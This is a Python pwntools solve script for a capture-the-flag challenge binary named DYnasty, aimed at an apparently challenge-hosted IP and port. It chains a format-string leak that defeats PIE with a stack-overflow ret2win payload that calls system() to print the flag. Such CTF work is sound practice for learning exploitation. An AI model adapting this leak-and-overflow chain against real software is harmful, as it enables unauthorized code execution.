#!/usr/bin/env python3
# Shaastra pwn/DYnasty  —  format-string leak + ret2win (pf -> system("cat D_A_flag.txt"))
# Run from a machine with raw TCP egress:  python3 solve_DYnasty.py
from pwn import *

context.binary = './DYnasty'          # keep the binary next to this script
context.log_level = 'info'
HOST, PORT = '34.100.195.217', 5000

# offsets from the (non-PIE-rebased) binary
MAIN_RET = 0x120c   # vuln's saved return address -> main+0xc  (leaked via %15$p)
RET      = 0x101a   # a bare `ret` gadget, used to 16-align the stack for system()
PF       = 0x1169   # pf(): system("cat D_A_flag.txt")

io = remote(HOST, PORT)

# ---- stage 1: format-string leak of a text pointer -> defeat PIE ----
io.recvuntil(b'input: ')
io.sendline(b'%15$p')                 # 15th printf arg == vuln's return address
leak = int(io.recvline().strip(), 16)
base = leak - MAIN_RET
assert base & 0xfff == 0, f'bad leak: {hex(leak)}'   # PIE base is page-aligned
log.success(f'leak = {hex(leak)}   PIE base = {hex(base)}   pf = {hex(base+PF)}')

# ---- stage 2: stack overflow via second unbounded scanf("%s") -> ret2win ----
io.recvuntil(b'again: ')
payload  = b'A' * 72                   # fill buf(rbp-0x40) + saved rbp
payload += p64(base + RET)             # align stack (avoid movaps crash in system)
payload += p64(base + PF)              # -> pf()
io.sendline(payload)

io.recvuntil(b'Shaastra{')
print('\nFLAG: Shaastra{' + io.recvuntil(b'}').decode())
io.close()
